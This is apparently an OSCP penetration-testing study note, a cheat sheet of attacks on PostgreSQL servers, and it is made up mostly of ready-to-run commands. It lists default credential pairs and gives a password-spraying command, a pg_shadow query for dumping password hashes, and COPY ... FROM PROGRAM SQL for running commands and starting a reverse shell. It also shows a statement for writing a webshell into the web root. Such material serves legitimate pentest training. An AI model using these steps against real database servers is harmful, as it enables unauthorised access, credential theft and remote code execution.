# PostgreSQL Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Default credentials | nothing | DB access |
| 2 | Password spraying | user list | valid login |
| 3 | Hash dump | valid login | password hashes |
| 4 | RCE via `COPY ... FROM PROGRAM` | superuser | command execution |
| 5 | File read / write | superuser | read files, write a webshell |

## 1. Default credentials

```shell
psql -h <ip> -U postgres -d postgres
```

```text
postgres:
postgres:postgres
postgres:password
postgres:admin
admin:admin
admin:password
postgres:123
dcmadmin:passw0rd
postgres:amber
```

## 2. Password spraying

```shell
nxc pgsql <ip> -u <user.list> -p '<password>' --continue-on-success
```

## 3. Hash dump

```sql
SELECT usename, passwd FROM pg_shadow;
```

> Hashes can be cracked offline or reused.

## 4. RCE via `COPY ... FROM PROGRAM`

Requires a superuser role.

```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'id';
SELECT * FROM cmd_exec;
DROP TABLE IF EXISTS cmd_exec;
```

**Reverse shell**

```sql
DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM '<reverse-shell>';
```

> [!caution]
> Can be a **rabbit hole**: you get a shell but cannot upgrade it.

## 5. File read / write

```sql
COPY (SELECT '') TO '/var/www/html/shell.php';
```

> Only with superuser and a writable path.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/5432 PostgreSQL/PostgreSQL|PostgreSQL]] — main note
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
